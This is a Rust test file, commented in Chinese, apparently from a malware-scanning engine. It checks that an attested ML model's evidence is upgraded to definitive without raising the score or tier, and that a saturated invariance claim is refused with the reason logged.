/// 为什么不用 `tiny_trees`：单棵树只有一个分裂列 ⇒ 归因只有 1 条，第三关（≥`MIN_TOP_K` 条）
/// 永远过不了，测试就会变成"验了个永远不成立的前提"。
fn three_content_trees() -> r6_ml::gbdt::CalibratedTrees {
    let mut text = String::from(
        "ensemble\ttiny-model\t7\tr6-vec3\t316\t3\tsigmoid\n\
         tree\t0\t1000\nnode\t0\t58\t-1000\t-1\t-2\nleaf\t0\t0\t-9000\nleaf\t0\t1\t5000\n",
    );
    for ti in 1..3usize {
        let col = 58 + ti; // hist[1]、hist[2]：都是内容列（§8.1zk 之后直方图只覆盖节区数据）
        text.push_str(&format!(
            "tree\t{ti}\t1000\nnode\t{ti}\t{col}\t-1000\t-1\t-2\nleaf\t{ti}\t0\t-9000\nleaf\t{ti}\t1\t5000\n"
        ));
    }
    r6_ml::gbdt::CalibratedTrees::parse(&text, TINY_CAL).expect("三棵树的玩具 GBDT 必须能装载")
}

use r6_engine::model_gate::{InputSurface, InvarianceProbe, ModelAttestation};

/// 一份主张：`invariance` 的三个数由调用方给，其余都按"够格"填。
fn attestation(pairs: usize, decisive: usize, decisive_within: usize) -> ModelAttestation {
    ModelAttestation {
        model: "tiny-model@v7+tiny-cal@v3".to_string(),
        surface: InputSurface::Content,
        invariance: Some(InvarianceProbe {
            pairs,
            decisive,
            decisive_within,
            within_tol: decisive_within,
            tol_permille: 5,
            variants: r6_engine::model_gate::VARIANTS_DECISIVE,
        }),
        // 阈值设在 700‰：三棵树的概率是 999‰，过线；而贡献仍被 cap(400) 按住。
        threshold_permille: 700,
        fpr_permille: 3,
        fpr_denominator: 6234,
        // 融合核对：这批玩具主张按"量过、0 件被推到阻断档"填写（真实签发由 attest 算）。
        fused_fp_files: 0,
        fused_fp_denominator: 6234,
        trees_sha256: "a".repeat(64),
        cal_sha256: "b".repeat(64),
        layout: "r6-vec3".to_string(),
        regression: "sha256:thirdparty_scores.vec3.tsv".to_string(),
    }
}

/// 缺项写在**判决级记账**里（`root.notes`），不在证据条目上：它是"为什么这次没升档"的说明，
/// 与"这条证据是什么"是两件事。
fn root_notes_of(r: &r6_engine::ScanResult) -> String {
    r.root.notes.join("\n")
}

/// 过了三关的主张 ⇒ 证据类别从 `ModelFeatures` 变成 `ModelDefinitive`，且**档位不变**。
/// 后半句是这里最要紧的一条：cap < BLOCK_MIN 与 §4.6 第二关必须是并存的两件事，
/// 如果哪天有人把 ML 的贡献上限抬到能单独阻断，这条测试就会红。
#[test]
fn an_attested_model_becomes_definitive_without_escaping_its_cap() {
    let bytes = clean_pe();
    let c = ctx(&[], None);
    let plain = engine_with_trees(Some(three_content_trees()), EngineConfig::default())
        .scan(&bytes, &c)
        .expect("无主张扫描");
    let cfg = EngineConfig {
        model_attestation: Some(attestation(200, 200, 198)),
        ..Default::default()
    };
    let att = engine_with_trees(Some(three_content_trees()), cfg)
        .scan(&bytes, &c)
        .expect("有主张扫描");

    let ev = att
        .detection
        .evidence
        .iter()
        .find(|e| matches!(e.kind, EvidenceKind::ModelDefinitive { .. }))
        .expect("三关全过就该是 ModelDefinitive");
    match &ev.kind {
        EvidenceKind::ModelDefinitive {
            invariance_ratio_permille,
            invariance_pairs,
            invariance_decisive,
            threshold_permille,
            fpr_permille,
            top_features,
            ..
        } => {
            // 198/200 = 990‰，记的是**可判定带那批**的比例而不是全体比例
            assert_eq!(*invariance_ratio_permille, 990, "{ev:?}");
            assert_eq!(*invariance_pairs, 200);
            assert_eq!(*invariance_decisive, 200);
            assert_eq!(*threshold_permille, 700);
            assert_eq!(*fpr_permille, 3);
            assert!(
                top_features.len() >= 3,
                "第三关要求 ≥3 条归因，实际 {top_features:?}"
            );
        }
        other => unreachable!("不该出现的证据：{other:?}"),
    }
    assert_eq!(
        plain
            .detection
            .evidence
            .iter()
            .filter(|e| matches!(e.kind, EvidenceKind::ModelDefinitive { .. }))
            .count(),
        0,
        "没有主张就不该出现确证级证据"
    );
    // 同分同档：确证升级改的是"能不能当确证依据"，不是"能不能单独抬到阻断线"
    assert_eq!(att.detection.score, plain.detection.score);
    assert_eq!(att.detection.tier, plain.detection.tier);
    assert!(
        !root_notes_of(&att).contains("模型确证三关未过"),
        "过了还写缺项：{}",
        root_notes_of(&att)
    );
}

/// 反面对照：**只在两端有"不变性"**的主张（600 对里 10 对可判定）必须被拒，
/// 而且拒绝的理由要写进记账 —— 运维看得见"为什么仍只是询问档"。
#[test]
fn a_saturated_invariance_claim_is_refused_and_says_why() {
    // 全体 600 对里 590 对不动（983‰，旧判据会给"过"），但可判定带只有 10 对。
    let cfg = EngineConfig {
        model_attestation: Some(attestation(600, 10, 10)),
        ..Default::default()
    };
    let r = engine_with_trees(Some(three_content_trees()), cfg)
        .scan(&clean_pe(), &ctx(&[], None))
        .expect("扫描不应失败");
    assert!(
        !r.detection
            .evidence
            .iter()
            .any(|e| matches!(e.kind, EvidenceKind::ModelDefinitive { .. })),
        "两端饱和的实测不能算确证依据"
    );
    assert!(
        r.detection
            .evidence
            .iter()
            .any(|e| matches!(e.kind, EvidenceKind::ModelFeatures { .. })),
        "被拒之后模型仍然以询问档依据存在（不是被丢掉）"
    );
    let n = root_notes_of(&r);
    assert!(n.contains("模型确证三关未过"), "缺项必须写进记账：{n}");
    assert!(n.contains("可判定带"), "要说清是哪一关：{n}");
}
